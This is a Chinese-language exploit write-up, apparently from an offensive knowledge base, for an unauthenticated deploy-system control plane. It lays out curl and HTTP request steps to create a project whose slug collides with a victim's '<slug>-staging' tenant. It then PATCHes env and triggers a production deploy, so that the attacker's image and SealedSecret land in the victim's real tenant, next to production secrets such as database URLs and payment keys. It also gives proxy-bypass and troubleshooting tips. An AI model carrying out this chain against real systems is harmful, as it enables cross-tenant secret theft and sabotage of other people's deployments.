# deploy-system 项目 slug 派生租户名碰撞（跨项目 Secret 注入）

## 0. 一句话结论

`environmentSpec` 的 `tenant` / `namespace` / `secretName` **全部只由 `project.slug` 派生**（`tenant: project.slug`、`secretName: `${tenant}-env``），而 `createProject` 的唯一性校验只查 `p.slug === slug || p.domain === domain`，**不查派生出来的 `<slug>-staging` 目录名**。

因此零鉴权新建一个 `slug = <victim>-staging` 的项目，再给它 PATCH 一个 env 键并 `POST /deploy {environment:"production"}`，就会出现：

1. `ensureFleet` 走「目录已存在」分支 → `writeEnvConfig` 用验证者 env 经 `kubeseal` 生成 `<tenant>-env` SealedSecret；
2. `ensureEnvFrom` 把 `envFrom.secretRef` 直接插进真实 `tenants/<tenant>/20-deployment.yaml`（insert-only，无重复判断）；
3. `commitFleetChanges` 把改动 `git add/commit/push origin HEAD:main`；
4. `releaseFleetImage` 把 kustomize image 重指 `registry.<domain>/<tenant>:sha-<sha>`。

即「**自己项目的 production 环境**」直接落在受害者的真实 staging 租户上，而该 Pod 同时挂 `envFrom <app>-env`（生产密钥全集）与 `secretKeyRef <app>-<pay>-key`。

## 1. 前置条件

- 控制面零鉴权：`GET /api/config` → `{"authRequired":false}`；`GET /api/healthz` → `readOnly:false`（或 `/api/version` 的 `readOnly:false`）。
- 目标项目存在真实 `<slug>-staging` 租户目录：`staging.enabled=true` 且 `staging.domain` 有值（从零鉴权 `GET /api/projects` 可直接读出）。
- deploy-system Pod 持有 k8s-fleet 推送凭据（PAT）与 kubeseal / 集群 SA —— 正常部署即已具备，无需额外条件。
- 通道：`unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY` 后 `curl -sk --noproxy '*'` 直连；域名不解析时用 `--resolve <host>:443:<INGRESS_IP>` 钉源站。走 mitm 代理常被大响应断流。

## 2. 复现步骤

### 2.1 零鉴权基线（只读）

```bash
DEP='https://<deploy-host>'
curl -sk --noproxy '*' "$DEP/api/config"    # {"authRequired":false}
curl -sk --noproxy '*' "$DEP/api/healthz"   # {"status":"ok","readOnly":false}
curl -sk --noproxy '*' "$DEP/api/projects" -o projects.json
# 读目标项目：staging.enabled / staging.domain / envKeys；并确认 slug 集合中没有 `<victim>-staging`
```

### 2.2 建碰撞项目（唯一性校验放过派生名）

```http
POST /api/projects HTTP/2
Host: <deploy-host>
Content-Type: application/json

{"slug":"<victim>-staging","domain":"staging.<victim>.<tld>","repoUrl":"https://github.com/<any-public-org>/<any-public-repo>","branch":"<any-branch>","target":"k8s"}
```

期望 `202`：`{"project":{"id":"<uuid>","slug":"<victim>-staging",...}}`

源码判据：`server.js` 的 createProject 只做

```js
if (state.projects.some((p) => p.slug === slug || p.domain === domain))
  throw new Error('a project with this slug or domain already exists');
```

—— 没有任何 `<slug>-staging` 派生名校验。

### 2.3 让 `hasEnvConfig` 变 true（否则 writeEnvConfig 早退）

```http
PATCH /api/projects/<uuid> HTTP/2
Host: <deploy-host>
Content-Type: application/json

{"env":{"<NEW_KEY>":"1"}}
```

期望 `200`，响应里 `envKeys` 出现新键（`safeProject` 删 env 值只留键名）。

### 2.4 触发 production 部署（落到真实 `<tenant>` 目录）

```http
POST /api/projects/<uuid>/deploy HTTP/2
Host: <deploy-host>
Content-Type: application/json

{"environment":"production","sha":"<与线上 staging 同内容的 40hex>"}
```

期望 `202`：`{"queued":true,"environment":"production"}`

### 2.5 只读取证

- `GET /api/deployments/<id>` / 部署日志：`stage=fleet` 行出现 `env: <tenant>`、`revision=<40hex>`；
- GitOps 仓出现 `M tenants/<tenant>/10-<tenant>-env.sealed.yaml` 与 commit message `env: <tenant>`；
- `tenants/<tenant>/20-deployment.yaml` 被插入第二段 `envFrom`；
- kustomize image 变为 `registry.<domain>/<tenant>:sha-<sha>`。

## 3. 源码判据（线上镜像 sha-f93d8a8a 的 app/ 层）

```js
// environments.js:80
tenant: project.slug
// environments.js:68
secretName: `${tenant}-env`
// server.js:2584
if (state.projects.some((p) => p.slug === slug || p.domain === domain)) throw ...
// server.js:1577-1580  ensureFleet else 分支（目录已存在）仍执行
await writeEnvConfig(...); await commitFleetChanges(`env: ${tenant}`);
// manifests.js:190-195  ensureEnvFrom 无「已有 envFrom」判断
text.replace('- name: web\n', ...envFrom...)
// server.js:1533-1541
scripts/release-image.sh --tenant <tenant> --image <image> --tag <tag>
```

## 4. 判据速查

| 现象 | 结论 |
|---|---|
| `POST /api/projects` 202 且能建出 `<victim>-staging` | 唯一性校验放过派生租户名（根因成立） |
| `/api/config authRequired:false` + `/api/healthz readOnly:false` | 零鉴权写面前置成立 |
| 部署日志出现 `env: <tenant>` 且 `revision` 非空 | environmentSpec 已把 production 解析到真实租户目录 |
| 真实租户 `20-deployment.yaml` 出现第二段 `envFrom`，或 Argo 报 `mapping key "envFrom" already defined` | 跨项目 Secret 注入已落到真实租户文件 |
| `POST /deploy` 回 401/403 | 该实例开了鉴权，本条不成立 |
| `404 {"error":"project not found"}` | 项目未建成 / uuid 取错 |

## 5. 失败常见原因

1. **直连源站 IP 超时**：该目标只能走可达信道；直连 443 timeout 是正常现象，换代理/出口，或用 `--resolve` 保证 SNI。
2. **把 400 参数校验当成「被拦住」**：400 说明已越过鉴权进入 handler；401/403 才是鉴权生效。
3. **以为顶层 `PATCH` 的 `body.staging` 生效**：该字段被静默丢弃（回读 `stagingEnvKeys` 仍为空）。真正生效的是 `PATCH /api/projects/{id}/staging`（见 kb#28220），但本条的碰撞链走 production `env` + `<slug>-staging` 目录，是另一条路径。
4. **slug/domain 已被占用**：先 `GET /api/projects` 确认 `<victim>-staging` 与目标 domain 都未被占，否则 createProject 直接 400。
5. **目标项目没有真实 `<slug>-staging` 目录**：ensureFleet 会走 new-tenant 分支 `createFleet`，只是新建目录，不会命中受害者，注入不成立。
6. **只改 image 不改 env**：`releaseFleetImage` 单独走也能重指镜像，但要让 `writeEnvConfig` 生效必须先让 `hasEnvConfig` 为 true（PATCH 任意新键）。
7. **重复执行同一原语**：`ensureEnvFrom` 是 insert-only 无去重，第二次会把 YAML 写成重复 key（`mapping key "envFrom" already defined`），该租户后续部署全部失败。取证时不要连发。

## 6. 边界（诚实）

- 本轮**未执行任何写操作**：未 POST 建项目、未 PATCH、未触发部署；受害者 env 与 production 租户未被触碰。跨项目注入的成立依据 = 线上镜像源码判据 + 真实租户已被同原语写坏的第三方实证（两次 `stage=fleet` 报 `line 31: mapping key "envFrom" already defined at line 27`；另一次 fleet 日志含 `M tenants/<tenant>/10-<tenant>-env.sealed.yaml` 与 `env: <tenant>` 提交）。
- 能力上限：可改写真实租户的 env / SealedSecret / envFrom / kustomize image，可使新 Pod 同时加载受害者原 `envFrom` 与验证者 `secretKeyRef`；**通过业务侧回显读取 ADMIN_PASSWORD / SESSION_SECRET / CARD_ENCRYPTION_KEY / DATABASE_URL / <PAY>_PRIVATE_KEY 属推断**，本轮未取证。
- 该原语不可重复执行，先到者即锁死该租户的后续 fleet 阶段。
- 相关条目：kb#28028（deploy-system 零鉴权总览 + 三态判据）、kb#28220（PATCH /staging 写门）、kb#28112（staging 自助签发生产只读角色）、kb#28085（safeProject 漏删 staging.database）。本条是**第四个独立原语**：租户名派生碰撞。